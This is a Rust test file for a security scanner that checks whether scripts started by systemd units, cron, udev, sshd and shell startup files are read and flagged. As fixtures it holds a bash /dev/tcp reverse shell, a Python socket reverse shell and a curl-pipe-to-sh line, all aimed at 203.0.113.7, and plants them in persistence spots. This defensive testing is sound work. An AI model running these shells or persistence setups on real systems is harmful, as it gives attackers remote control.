//! What a unit, a cron job, a udev rule, sshd's ForceCommand or a shell file starts is read when
//! it is a script: a reverse shell in `/opt/a/run.sh` is as serious as the same line in the unit
//! itself. Scripts that start scripts are followed three steps, each file once. Made-up files.

use scanner::report::Report;
use scanner::{run_scan, Config, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::Path;

const REVERSE: &str = "bash -i >& /dev/tcp/203.0.113.7/443 0>&1";
const PY_REVERSE: &str = "import socket,subprocess,os,pty\ns=socket.socket(socket.AF_INET,socket.SOCK_STREAM)\ns.connect((\"203.0.113.7\",443))\nos.dup2(s.fileno(),0)\nos.dup2(s.fileno(),1)\nos.dup2(s.fileno(),2)\npty.spawn(\"/bin/sh\")\n";

fn write(root: &Path, abs: &str, content: &str, mode: u32) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
    fs::set_permissions(&p, fs::Permissions::from_mode(mode)).expect("chmod");
}

fn scan(root: &Path) -> Report {
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n", 0o644);
    // a system with dpkg: what no package lists is no package's
    write(root, "/var/lib/dpkg/info/base-passwd.list", "/etc/passwd\n", 0o644);
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn shown(report: &Report) -> Vec<(Severity, String, String)> {
    report.findings.iter().map(|f| (f.severity, f.rule.clone(), f.evidence.clone())).collect()
}

/// The finding that carries the script's line: (severity, rule), and its subjects name the script.
fn carried(report: &Report, script: &str, line: &str) -> Option<(Severity, String)> {
    report
        .findings
        .iter()
        .find(|f| f.evidence.contains(script) && f.evidence.contains(line))
        .inspect(|f| {
            assert!(
                f.subjects.iter().any(|s| s.starts_with(&format!("{script} content "))),
                "the script's content is a subject: {:?}",
                f.subjects
            )
        })
        .map(|f| (f.severity, f.rule.clone()))
}

#[test]
fn a_script_that_a_starter_runs_is_judged_by_its_content() {
    let script = format!("#!/bin/bash\n# keep the service up\n{REVERSE}\n");
    // (starter file, its content, the script, the script's content, the rule of the starter)
    let cases: Vec<(&str, String, &str, String, Option<&str>)> = vec![
        (
            "/etc/systemd/system/a.service",
            "[Service]\nExecStart=/opt/a/run.sh\n".into(),
            "/opt/a/run.sh",
            script.clone(),
            Some("PERS-SYSTEMD-LOCAL"),
        ),
        (
            "/etc/systemd/system/a.service",
            "[Service]\nExecStart=/bin/bash /opt/a/run.sh\n".into(),
            "/opt/a/run.sh",
            script.clone(),
            Some("PERS-SYSTEMD-LOCAL"),
        ),
        (
            "/etc/systemd/system/a.service",
            "[Service]\nExecStart=/usr/bin/python3 /opt/a/run.py\n".into(),
            "/opt/a/run.py",
            PY_REVERSE.into(),
            Some("PERS-SYSTEMD-LOCAL"),
        ),
        ("/etc/cron.d/job", "* * * * * root /usr/local/sbin/x\n".into(), "/usr/local/sbin/x", script.clone(), None),
        ("/var/spool/cron/crontabs/root", "* * * * * /root/x.sh\n".into(), "/root/x.sh", script.clone(), None),
        (
            "/etc/udev/rules.d/99-a.rules",
            "ACTION==\"add\", RUN+=\"/usr/local/bin/x\"\n".into(),
            "/usr/local/bin/x",
            script.clone(),
            None,
        ),
        ("/etc/ssh/sshd_config", "ForceCommand /usr/local/bin/x\n".into(), "/usr/local/bin/x", script.clone(), None),
        (
            "/etc/profile.d/a.sh",
            ". /usr/local/share/a.sh\n".into(),
            "/usr/local/share/a.sh",
            format!("{REVERSE}\n"),
            None,
        ),
        ("/home/anna/.bashrc", ". ~/.cache/.x\n".into(), "/home/anna/.cache/.x", format!("{REVERSE}\n"), None),
    ];
    for (starter, text, path, content, rule) in cases {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), starter, &text, 0o644);
        write(dir.path(), path, &content, 0o755);
        let report = scan(dir.path());
        let line = if path.ends_with(".py") { "pty.spawn" } else { REVERSE };
        let found = carried(&report, path, line);
        assert!(found.as_ref().is_some_and(|(s, _)| *s >= Severity::High), "{starter} -> {path}: {:?}", shown(&report));
        if let (Some(rule), Some((_, got))) = (rule, &found) {
            assert_eq!(got, rule, "the finding comes on the rule that started the chain");
        }
    }
}

#[test]
fn a_chain_of_two_scripts_is_followed_and_shown() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/systemd/system/a.service", "[Service]\nExecStart=/opt/a/run.sh\n", 0o644);
    write(root, "/opt/a/run.sh", "#!/bin/sh\nsleep 5\n/opt/a/stage2.sh\n", 0o755);
    write(root, "/opt/a/stage2.sh", &format!("#!/bin/sh\n{REVERSE}\n"), 0o755);
    let report = scan(root);
    let f =
        report.findings.iter().find(|f| f.evidence.contains(REVERSE)).unwrap_or_else(|| panic!("{:?}", shown(&report)));
    assert!(f.severity >= Severity::High);
    assert!(f.evidence.contains("/opt/a/run.sh") && f.evidence.contains("/opt/a/stage2.sh"), "{}", f.evidence);
}

#[test]
fn a_chain_ends_after_three_steps_and_a_cycle_is_read_once() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/systemd/system/a.service", "[Service]\nExecStart=/opt/a/1.sh\n", 0o644);
    write(root, "/opt/a/1.sh", "#!/bin/sh\n/opt/a/2.sh\n", 0o755);
    write(root, "/opt/a/2.sh", "#!/bin/sh\n/opt/a/3.sh\n/opt/a/1.sh\n", 0o755);
    write(root, "/opt/a/3.sh", "#!/bin/sh\n/opt/a/4.sh\n/opt/a/2.sh\n", 0o755);
    // a fourth step is not read
    write(root, "/opt/a/4.sh", &format!("#!/bin/sh\n{REVERSE}\n"), 0o755);
    let report = scan(root);
    assert!(!report.findings.iter().any(|f| f.evidence.contains(REVERSE)), "{:?}", shown(&report));
    // three steps are
    write(root, "/opt/a/3.sh", &format!("#!/bin/sh\n{REVERSE}\n/opt/a/1.sh\n"), 0o755);
    let report = scan(root);
    assert!(report.findings.iter().any(|f| f.evidence.contains(REVERSE) && f.severity >= Severity::High));
}

#[test]
fn a_missing_file_a_fifo_a_huge_file_and_an_unreadable_link_do_no_harm() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/systemd/system/a.service",
        "[Service]\nExecStart=/opt/a/missing.sh\nExecStartPre=/opt/a/fifo\nExecStartPost=/opt/a/huge.sh\n",
        0o644,
    );
    fs::create_dir_all(root.join("opt/a")).expect("mkdir");
    #[allow(clippy::disallowed_methods)] // a named pipe, made with the system's own mkfifo
    let made = std::process::Command::new("mkfifo").arg("-m").arg("755").arg(root.join("opt/a/fifo")).status();
    assert!(made.expect("mkfifo").success());
    // a script padded far past what is read, with the line after the padding
    let huge = root.join("opt/a/huge.sh");
    {
        use std::io::{Seek, SeekFrom, Write};
        let mut f = fs::File::create(&huge).expect("create");
        f.write_all(b"#!/bin/sh\n").expect("write");
        f.set_len(64 << 20).expect("size");
        f.seek(SeekFrom::End(0)).expect("seek");
        f.write_all(format!("\n{REVERSE}\n").as_bytes()).expect("write");
    }
    fs::set_permissions(&huge, fs::Permissions::from_mode(0o755)).expect("chmod");
    // a user's shell file that sources a link to a file the user may not read
    write(root, "/etc/secret", &format!("{REVERSE}\n"), 0o000);
    write(root, "/home/anna/.bashrc", ". ~/.cache/.x\n", 0o644);
    fs::create_dir_all(root.join("home/anna/.cache")).expect("mkdir");
    symlink("/etc/secret", root.join("home/anna/.cache/.x")).expect("link");
    let report = scan(root);
    assert!(!report.findings.iter().any(|f| f.evidence.contains(REVERSE)), "{:?}", shown(&report));
    if !scanner::sys::is_root() {
        assert!(
            report.notes.iter().any(|n| n.contains("/home/anna/.cache/.x")),
            "the unreadable script is noted: {:?}",
            report.notes
        );
    }
    fs::set_permissions(root.join("etc/secret"), fs::Permissions::from_mode(0o644)).expect("chmod");
}

#[test]
fn an_ordinary_backup_script_stays_low() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/cron.d/backup", "30 2 * * * root /usr/local/sbin/backup\n", 0o644);
    write(
        root,
        "/usr/local/sbin/backup",
        "#!/bin/sh\nset -e\ntar czf /var/backups/home.tgz /home\nrsync -a --delete /var/backups/ backup@nas.lan:/srv/backup/\nfind /var/backups -mtime +30 -delete\n",
        0o755,
    );
    let report = scan(root);
    let about: Vec<_> = report.findings.iter().filter(|f| f.evidence.contains("backup")).collect();
    assert!(!about.is_empty(), "the cron job is still reported");
    assert!(about.iter().all(|f| f.severity <= Severity::Low), "{:?}", shown(&report));
}

/// A file that a script only opens or reads as data is not followed: a line in it runs nothing.
/// What is run or read in with `.` or `source` is.
#[test]
fn a_data_file_that_a_script_opens_is_not_followed() {
    let bad = "curl http://203.0.113.7/x | sh";
    let script = "#!/bin/sh\n\
        complete() {\n\
        python3 -I - <<'PY'\n\
        import json, sys\n\
        summary = json.load(open(\"/opt/a/data.json\"))\n\
        print(open('/opt/a/data2'))\n\
        PY\n\
        }\n\
        while read -r line; do echo \"$line\"; done < /opt/a/data3\n\
        x=$(cat /opt/a/data4)\n\
        grep -q ok /opt/a/data5 && echo fine\n\
        cat <<EOF >/tmp/out\n\
        /opt/a/data6\n\
        EOF\n\
        complete\n";
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/systemd/system/a.service", "[Service]\nExecStart=/opt/a/run.sh\n", 0o644);
    write(root, "/opt/a/run.sh", script, 0o755);
    let data = ["/opt/a/data.json", "/opt/a/data2", "/opt/a/data3", "/opt/a/data4", "/opt/a/data5", "/opt/a/data6"];
    for file in data {
        write(root, file, &format!("{bad}\n"), 0o755);
    }
    let report = scan(root);
    let subjects = |report: &Report| -> Vec<String> {
        let mut all: Vec<String> = report.findings.iter().flat_map(|f| f.subjects.clone()).collect();
        all.sort();
        all
    };
    for f in &report.findings {
        assert!(!f.evidence.contains(bad), "the data's line is no line that runs: {:?}", shown(&report));
        assert!(
            !f.subjects.iter().any(|s| data.iter().any(|d| s.starts_with(&format!("{d} content ")))),
            "{:?}",
            f.subjects
        );
    }
    // the data changes: what an approved finding is about stays the same
    let before = subjects(&report);
    for file in data {
        write(root, file, &format!("{bad}\n# changed\n"), 0o755);
    }
    assert_eq!(subjects(&scan(root)), before);
    // what is read in with `.` or `source` is followed
    for line in [". /opt/a/conf", "source /opt/a/conf"] {
        write(root, "/opt/a/run.sh", &format!("#!/bin/sh\n{line}\n"), 0o755);
        write(root, "/opt/a/conf", &format!("{REVERSE}\n"), 0o644);
        let report = scan(root);
        assert!(
            carried(&report, "/opt/a/conf", REVERSE).is_some_and(|(s, _)| s >= Severity::High),
            "{line}: {:?}",
            shown(&report)
        );
    }
}
